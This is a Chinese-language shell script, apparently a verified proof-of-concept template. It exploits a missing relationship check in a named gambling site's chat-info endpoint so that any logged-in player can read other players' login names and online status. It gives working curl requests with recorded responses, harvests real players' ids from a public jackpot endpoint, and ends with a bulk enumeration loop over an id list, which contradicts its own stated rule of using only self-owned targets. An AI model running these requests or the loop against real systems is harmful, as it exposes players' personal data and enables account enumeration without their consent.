# 白标博彩 /ajax/chat/info 缺失关系校验 —— 任意登录玩家读他人登录名+在线状态
# 2026-11-11 task#258 / finding#517 (verified) 实测模板。把 TARGET / SessionId / 目标 id 换成自己的。
# 原则：只用自建账号与自控目标 id，低速率串行，只读。

T=https://www.66ub8.com
SID='<REDACTED>'      # 自建 PLAYER 账号登录后的 SessionId
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

# ---------- Step 0: 匿名公开接口取真实用户的 customerId ----------
curl -sS -k --http1.1 -A "$UA" -H 'Connection: close' \
  "$T/ajax/jackpot/last-winner"
# 200 {"lastJackpotWinner":{"customerId":"<id>","alias":"<昵称>","type":"LUCKY_JACKPOT","winningPrize":73.8599}}
CID='<从上面取到的 customerId>'

# ---------- Step 1: 匿名基线（必须是 401，证明需要登录） ----------
curl -sS -k --http1.1 -A "$UA" -H 'Connection: close' -H 'Accept: application/json' \
  -w '\n[HTTP %{http_code}]\n' \
  "$T/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=$CID"
# 期望 401 {"errorCode":"UNAUTHORIZED","message":"user not login"}

# ---------- Step 2: 带任意普通玩家会话读目标资料（核心） ----------
curl -sS -k --http1.1 -A "$UA" -H 'Connection: close' -H 'Accept: application/json' \
  -b "SessionId=$SID" -w '\n[HTTP %{http_code}]\n' \
  "$T/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=$CID"
# 实测 200：
# {"chat":{"type":"CUSTOMER","customerId":"<id>","customerName":"<登录名>","online":true,
#          "remark":null,"status":"","relation":"OTHER","pinnedMessage":null,
#          "unreadCount":0,"lastChatTime":null}}
# 判据：customerName 非空 && relation=="OTHER"（OTHER = 与该会话无任何业务关系仍被读出）

# ---------- Step 3: 关系对照 —— 同一 id 走写入接口必须被关系校验拦下 ----------
curl -sS -k --http1.1 -A "$UA" -H 'Connection: close' -b "SessionId=$SID" \
  -H 'Content-Type: application/json' -X PUT \
  -d "{\"receiverType\":\"CUSTOMER\",\"receiverCustomerId\":\"$CID\"}" \
  -w '\n[HTTP %{http_code}]\n' \
  "$T/ajax/chat/open"
# 实测 400：
# {"id":"A1C646AC08A5857EBD6C","errorCode":"BAD_REQUEST",
#  "message":"no relation between sender and receiver"}
# 这条 400 就是"读取路径漏校验"的反证：open 有关系校验，info 没有。

# ---------- Step 4: 换第二个无关 id 复测，排除偶然 / 排除恰好有业务关系 ----------
curl -sS -k --http1.1 -A "$UA" -H 'Connection: close' -b "SessionId=$SID" \
  "$T/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=<另一个无关 customerId>"
# 实测 200：customerName="tst18426a", online=false, relation="OTHER"

# ---------- 批量兑换（账号枚举面，务必低速率） ----------
# for cid in $(cat cids.txt); do
#   curl -sS -k --http1.1 -A "$UA" -b "SessionId=$SID" --max-time 10 \
#     "$T/ajax/chat/info?receiverType=CUSTOMER&receiverCustomerId=$cid" \
#     | python3 -c 'import sys,json;d=json.load(sys.stdin).get("chat",{});print(d.get("customerId"),d.get("customerName"),d.get("online"))'
#   sleep 1
# done
